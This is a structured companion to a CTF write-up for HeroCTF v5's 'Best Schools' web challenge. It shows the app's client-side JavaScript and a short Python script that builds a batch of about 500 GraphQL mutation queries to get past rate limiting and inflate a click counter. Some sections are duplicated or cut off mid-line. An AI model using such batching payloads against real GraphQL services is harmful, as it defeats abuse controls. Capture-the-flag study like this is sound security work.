# Best Schools

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A50910FA1C20E844`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/Web/Best-Schools/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Web/Best-Schools/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

177 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

177 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Best Schools and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

python

## Phases

### enumeration: Enumeration

Home page: In here, we can add 1 to the number of clicks in each school, and get the flag. We can try to click the "Get The Flag!" button: When we clicked that, it returns "'Flag CyberSecurity School' is not the best, no flag for you". With that said, our goal should be getting more than 1337 number of clicks in "Flag CyberSecurity School". Now, if we proxy through our requests, we can see the following GraphQL queries: View source page: When we click the "Get The Flag!" button, it'll send a GET

```js
function updateNbClick(schoolName)
{
    var updated_school = [];
    fetch("/graphql", {
        method: "POST",
        headers:{
                "Content-Type": "application/json",
                "Accept": "application/json"
            },
            body: JSON.stringify({query: `mutation { increaseClickSchool(schoolName: "${schoolName}"){schoolId, nbClick} }`})
    }).then(r => r.json())
    .then(
        function(data)
        {
            if(data.error != undefined)
            {
                alert(data.error)
            }
            document.getElementById(`click${data.data.increaseClickSchool.schoolId}`).innerHTML = data.data.increaseClickSchool.nbClick
        }
    )
}
```

**Expected:** [...]
            
                Welcome on the school ranking app !
                It's very simple, just click on "i'm at this school" and the ranking will be updated !
                
                
            
[...]
    
    [...]
    function getFlag()
        {
            fetch("/flag", {
                method: "GET",
                headers:{
                        "Content-Type": "application/json",
                        "Accept": "application/json"
                }
            }).then(r => r.json())
            .then(
                function(data)
                {
                    alert(data.data)
                }
            )
        }
    [...]
    
...

        var schoolNames = ["Cyber Super School","University Of Cybersecurity","Flag CyberSecurity School","The Best Best CyberSecurity School"]
        function updateHtml(res_graphql)
        {
            $("#ranking").empty();
            var best_school = res_graphql[0].data.getNbC

### exploitation: Exploitation

That being said, it has implemented rate limiting. Hmm that's weird!! Can we bypass that?? Yes we can, and it's an attack in GraphQL: *GraphQL Batching Attack* In Paulo A. Silva blog, we could send multiple queries: Let's try that! Oh!! it works!! Now, let's copy those mutation query more than 1337 times, and we should able to get the flag! Generating payload Python script: We're very close! Nice! Let's get the flag! Flag: <REDACTED_FLAG>

```py
#!/usr/bin/env python3

if __name__ == '__main__':
    batchingPayload = '''{"query":"mutation { increaseClickSchool(schoolName: \\"Flag CyberSecurity School\\"){schoolId, nbClick} }"},'''
    lastBatchingPayload = '''{"query":"mutation { increaseClickSchool(schoolName: \\"Flag CyberSecurity School\\"){schoolId, nbClick} }"}'''
    print(f'[{batchingPayload * 499}{lastBatchingPayload}]')
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/Web/Best-Schools/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Web/Best-Schools/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
